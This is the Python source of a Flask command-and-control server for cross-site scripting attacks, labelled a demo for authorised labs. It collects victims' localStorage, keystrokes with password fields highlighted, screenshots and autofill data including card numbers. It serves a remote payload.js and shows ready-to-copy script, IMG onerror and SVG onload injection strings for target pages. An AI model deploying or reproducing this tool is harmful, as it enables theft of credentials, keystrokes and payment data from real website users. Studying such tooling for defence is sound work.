from flask import Flask, request, jsonify, render_template_string, Response
from datetime import datetime
import base64, os

app = Flask(__name__)

store = {
    "storage":    [],
    "keylog":     [],
    "screenshot": [],
    "autofill":   [],
}

def ts():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

# ─── CORS ────────────────────────────────────────────────────
@app.after_request
def cors(r):
    r.headers["Access-Control-Allow-Origin"]  = "*"
    r.headers["Access-Control-Allow-Headers"] = "Content-Type"
    r.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
    return r

@app.route("/api/<path:p>", methods=["OPTIONS"])
def preflight(p):
    return "", 204

# ─── API ENDPOINTS ───────────────────────────────────────────
@app.route("/api/storage", methods=["POST"])
def recv_storage():
    d = request.json or {}
    entry = { "time": ts(), "url": d.get("url","?"), "storage": d.get("storage",{}) }
    store["storage"].append(entry)
    print(f"[+] localStorage  — {entry['url']}")
    return "ok"

@app.route("/api/keylog", methods=["POST"])
def recv_keylog():
    d = request.json or {}
    entries = d.get("entries", [])
    for e in entries:
        store["keylog"].append(e)
    print(f"[+] Keylog        — {len(entries)} keys received")
    return "ok"

@app.route("/api/screenshot", methods=["POST"])
def recv_screenshot():
    d = request.json or {}
    img_data = d.get("image", "")
    os.makedirs("screenshots", exist_ok=True)
    fname = f"screenshots/{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
    if "," in img_data:
        raw = base64.b64decode(img_data.split(",")[1])
        with open(fname, "wb") as f:
            f.write(raw)
    entry = { "time": ts(), "url": d.get("url","?"), "image": img_data, "file": fname }
    store["screenshot"].append(entry)
    print(f"[+] Screenshot    — saved {fname}")
    return "ok"

@app.route("/api/autofill", methods=["POST"])
def recv_autofill():
    d = request.json or {}
    entry = { "time": ts(), "url": d.get("url","?"), "data": d.get("data",{}) }
    store["autofill"].append(entry)
    print(f"[+] Autofill      — {list(entry['data'].keys())}")
    return "ok"

@app.route("/beacon")
def beacon():
    return "", 204

@app.route("/api/data")
def get_data():
    return jsonify({
        "storage":           store["storage"],
        "keylog":            store["keylog"],
        "screenshot":        [{k:v for k,v in s.items() if k != "image"} for s in store["screenshot"]],
        "screenshot_images": [s["image"] for s in store["screenshot"]],
        "autofill":          store["autofill"],
        "counts": {
            "storage":    len(store["storage"]),
            "keylog":     len(store["keylog"]),
            "screenshot": len(store["screenshot"]),
            "autofill":   len(store["autofill"]),
        }
    })

# ─── SERVE payload.js ────────────────────────────────────────
@app.route("/payload.js")
def serve_payload():
    try:
        with open("payload.js", "r") as f:
            content = f.read()
        return Response(content, mimetype="application/javascript",
                        headers={"Access-Control-Allow-Origin": "*"})
    except FileNotFoundError:
        return "// payload.js not found", 404

# ─── WEB UI ──────────────────────────────────────────────────
HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>XSS Demo — C2 Panel</title>
<style>
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
  :root {
    --bg:      #0d0d0d;
    --surface: #141414;
    --border:  #222;
    --accent:  #e8e8e8;
    --muted:   #555;
    --green:   #4ade80;
    --red:     #f87171;
    --yellow:  #fbbf24;
    --blue:    #60a5fa;
    --text:    #c9c9c9;
    --mono:    'JetBrains Mono', 'Fira Code', monospace;
  }
  body { background:var(--bg); color:var(--text); font-family:var(--mono); font-size:13px; min-height:100vh; }
  header { border-bottom:1px solid var(--border); padding:14px 24px; display:flex; align-items:center; gap:12px; position:sticky; top:0; background:var(--bg); z-index:10; }
  header .dot { width:8px; height:8px; border-radius:50%; background:var(--green); animation:pulse 2s infinite; }
  @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.3} }
  header h1 { font-size:13px; color:var(--accent); letter-spacing:0.1em; }
  header .sub { color:var(--muted); font-size:11px; margin-left:auto; }
  .tabs { display:flex; border-bottom:1px solid var(--border); padding:0 24px; }
  .tab { padding:10px 18px; cursor:pointer; color:var(--muted); border-bottom:2px solid transparent; transition:all .15s; font-size:12px; letter-spacing:0.05em; user-select:none; display:flex; align-items:center; gap:7px; }
  .tab:hover { color:var(--accent); }
  .tab.active { color:var(--accent); border-bottom-color:var(--accent); }
  .badge { background:var(--border); color:var(--muted); padding:1px 6px; border-radius:10px; font-size:10px; min-width:18px; text-align:center; }
  .tab.active .badge { background:var(--accent); color:var(--bg); }
  .panel { display:none; padding:20px 24px; }
  .panel.active { display:block; }
  .empty { text-align:center; color:var(--muted); padding:60px 0; font-size:12px; }
  .card { background:var(--surface); border:1px solid var(--border); border-radius:6px; margin-bottom:10px; overflow:hidden; }
  .card-head { padding:8px 14px; border-bottom:1px solid var(--border); display:flex; align-items:center; gap:10px; font-size:11px; color:var(--muted); }
  .card-head .time { color:var(--yellow); }
  .card-head .url  { color:var(--blue); flex:1; overflow:hidden; text-overflow:ellipsis; white-space:nowrap; }
  .card-body { padding:12px 14px; }
  table { width:100%; border-collapse:collapse; }
  td { padding:4px 8px; vertical-align:top; }
  td:first-child { color:var(--muted); width:160px; white-space:nowrap; }
  td:last-child  { color:var(--accent); word-break:break-all; }
  tr:nth-child(even) td { background:rgba(255,255,255,.02); }
  .keylog-stream { line-height:1.8; word-break:break-all; color:var(--accent); max-height:200px; overflow-y:auto; }
  .k-special { color:var(--yellow); }
  .k-pass    { color:var(--red); }
  .ss-grid { display:grid; grid-template-columns:repeat(auto-fill,minmax(260px,1fr)); gap:12px; }
  .ss-card { background:var(--surface); border:1px solid var(--border); border-radius:6px; overflow:hidden; }
  .ss-card img { width:100%; display:block; cursor:pointer; }
  .ss-card img:hover { opacity:.85; }
  .ss-meta { padding:8px 10px; font-size:11px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis; }
  .af-key { color:var(--muted); }
  .af-val { color:var(--green); }
  .af-cc  { color:var(--red); }
  #lb { display:none; position:fixed; inset:0; background:rgba(0,0,0,.92); z-index:100; align-items:center; justify-content:center; }
  #lb.open { display:flex; }
  #lb img { max-width:92vw; max-height:92vh; border:1px solid var(--border); }
  #lb-close { position:absolute; top:20px; right:24px; color:var(--muted); font-size:22px; cursor:pointer; }
  .payload-box { background:var(--surface); border:1px solid var(--border); border-radius:6px; padding:16px; font-size:12px; color:var(--green); white-space:pre-wrap; word-break:break-all; line-height:1.6; }
  button.copy-btn { margin-top:10px; background:none; border:1px solid var(--border); color:var(--muted); padding:6px 14px; border-radius:4px; cursor:pointer; font-family:var(--mono); font-size:11px; transition:all .15s; }
  button.copy-btn:hover { border-color:var(--accent); color:var(--accent); }
  .label { font-size:11px; color:var(--muted); margin-bottom:8px; letter-spacing:0.05em; }
</style>
</head>
<body>

<header>
  <div class="dot"></div>
  <h1>XSS C2 — DEMO PANEL test it working</h1>
  <span class="sub" id="last-update">waiting...</span>
</header>

<div class="tabs">
  <div class="tab active" data-tab="storage">localStorage <span class="badge" id="cnt-storage">0</span></div>
  <div class="tab" data-tab="keylog">Keylog <span class="badge" id="cnt-keylog">0</span></div>
  <div class="tab" data-tab="screenshot">Screenshots <span class="badge" id="cnt-screenshot">0</span></div>
  <div class="tab" data-tab="autofill">Autofill <span class="badge" id="cnt-autofill">0</span></div>
  <div class="tab" data-tab="payload">Payload</div>
</div>

<div class="panel active" id="panel-storage">
  <div id="storage-list"><div class="empty">No localStorage data yet</div></div>
</div>

<div class="panel" id="panel-keylog">
  <div id="keylog-list"><div class="empty">No keystrokes yet</div></div>
</div>

<div class="panel" id="panel-screenshot">
  <div class="ss-grid" id="screenshot-list"><div class="empty" style="grid-column:1/-1">No screenshots yet</div></div>
</div>

<div class="panel" id="panel-autofill">
  <div id="autofill-list"><div class="empty">No autofill data yet</div></div>
</div>

<div class="panel" id="panel-payload">
  <div class="label">INJECT THIS INTO THE TARGET PAGE</div>
  <div class="payload-box" id="payload-text"></div>
  <button class="copy-btn" onclick="copyPayload()">Copy payload</button>
  <br><br>
  <div class="label">USAGE OPTIONS</div>
  <div class="card">
    <div class="card-body">
      <table>
        <tr><td>Script tag</td><td id="usage-script"></td></tr>
        <tr><td>IMG onerror</td><td id="usage-img"></td></tr>
        <tr><td>SVG onload</td><td id="usage-svg"></td></tr>
      </table>
    </div>
  </div>
</div>

<div id="lb">
  <span id="lb-close" onclick="closeLb()">✕</span>
  <img id="lb-img" src="">
</div>

<script>
document.querySelectorAll('.tab').forEach(function(t){
  t.addEventListener('click', function(){
    document.querySelectorAll('.tab').forEach(function(x){ x.classList.remove('active'); });
    document.querySelectorAll('.panel').forEach(function(x){ x.classList.remove('active'); });
    t.classList.add('active');
    document.getElementById('panel-' + t.dataset.tab).classList.add('active');
  });
});

function esc(s){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
}

function kvTable(obj){
  if(!obj || Object.keys(obj).length===0) return '<span style="color:#555">empty</span>';
  return '<table>' + Object.entries(obj).map(function(e){
    return '<tr><td>'+esc(e[0])+'</td><td>'+esc(e[1])+'</td></tr>';
  }).join('') + '</table>';
}

function openLb(src){ document.getElementById('lb-img').src=src; document.getElementById('lb').classList.add('open'); }
function closeLb(){ document.getElementById('lb').classList.remove('open'); }

function render(data){
  document.getElementById('last-update').textContent = 'updated ' + new Date().toLocaleTimeString();
  ['storage','keylog','screenshot','autofill'].forEach(function(k){
    document.getElementById('cnt-'+k).textContent = data.counts[k];
  });

  if(data.storage.length){
    document.getElementById('storage-list').innerHTML = data.storage.slice().reverse().map(function(s){
      return '<div class="card"><div class="card-head"><span class="time">'+esc(s.time)+'</span><span class="url">'+esc(s.url)+'</span></div><div class="card-body">'+kvTable(s.storage)+'</div></div>';
    }).join('');
  }

  if(data.keylog.length){
    var groups=[],cur=null;
    data.keylog.forEach(function(k){
      if(!cur||cur.url!==k.url){ cur={url:k.url,entries:[]}; groups.push(cur); }
      cur.entries.push(k);
    });
    document.getElementById('keylog-list').innerHTML = groups.slice().reverse().map(function(g){
      var stream = g.entries.map(function(e){
        var isPass=e.fieldType==='password', isSpec=e.key.startsWith('[');
        return '<span class="'+(isPass?'k-pass':isSpec?'k-special':'')+'">'+esc(e.key)+'</span>';
      }).join('');
      var fieldSummary={};
      g.entries.forEach(function(e){
        var k=(e.field||'unknown')+'('+(e.fieldType||'?')+')';
        fieldSummary[k]=(fieldSummary[k]||0)+1;
      });
      var time=g.entries[0].ts?g.entries[0].ts.replace('T',' ').slice(0,19):'';
      return '<div class="card"><div class="card-head"><span class="time">'+esc(time)+'</span><span class="url">'+esc(g.url)+'</span></div><div class="card-body"><div class="keylog-stream">'+stream+'</div><div style="margin-top:10px;color:#555;font-size:11px">Fields: '+Object.entries(fieldSummary).map(function(e){ return e[0]+' ×'+e[1]; }).join(' | ')+'</div></div></div>';
    }).join('');
  }

  if(data.screenshot.length){
    document.getElementById('screenshot-list').innerHTML = data.screenshot_images.map(function(img,i){
      var meta=data.screenshot[i];
      return '<div class="ss-card"><img src="'+img+'" onclick="openLb(\''+img+'\')" title="Click to enlarge"><div class="ss-meta">'+esc(meta.time)+' — '+esc(meta.url)+'</div></div>';
    }).join('');
  }

  if(data.autofill.length){
    var CC=['cc-number','cc-csc','cc-exp','cc-name'];
    document.getElementById('autofill-list').innerHTML = data.autofill.slice().reverse().map(function(af){
      var rows=Object.entries(af.data).map(function(e){
        return '<tr><td class="af-key">'+esc(e[0])+'</td><td class="'+(CC.includes(e[0])?'af-cc':'af-val')+'">'+esc(e[1])+'</td></tr>';
      }).join('');
      return '<div class="card"><div class="card-head"><span class="time">'+esc(af.time)+'</span><span class="url">'+esc(af.url)+'</span></div><div class="card-body"><table>'+rows+'</table></div></div>';
    }).join('');
  }
}

function poll(){ fetch('/api/data').then(function(r){ return r.json(); }).then(render).catch(function(){}); }
poll();
setInterval(poll, 3000);

var host = location.origin;
var payloadSrc = host + '/payload.js';
var scriptTag = '<script src="' + payloadSrc + '"><\\/script>';
var imgTag = '<img src=x onerror="var s=document.createElement(\'script\');s.src=\'' + payloadSrc + '\';document.head.appendChild(s)">';
var svgTag = '<svg onload="var s=document.createElement(\'script\');s.src=\'' + payloadSrc + '\';document.head.appendChild(s)">';

document.getElementById('payload-text').textContent = scriptTag;
document.getElementById('usage-script').textContent = scriptTag;
document.getElementById('usage-img').textContent    = imgTag;
document.getElementById('usage-svg').textContent    = svgTag;

function copyPayload(){
  navigator.clipboard.writeText(scriptTag).then(function(){
    var b=document.querySelector('.copy-btn');
    b.textContent='Copied!';
    setTimeout(function(){ b.textContent='Copy payload'; },1500);
  });
}
</script>
</body>
</html>"""

@app.route("/")
def index():
    return render_template_string(HTML)

if __name__ == "__main__":
    print("""
  ╔══════════════════════════════════════════════╗
  ║   XSS Demo C2 Server — Authorized Labs Only  ║
  ╚══════════════════════════════════════════════╝
  Dashboard  →  http://0.0.0.0:8000
  Payload    →  http://0.0.0.0:8000/payload.js
""")
    app.run(host="0.0.0.0", port=8000, debug=False)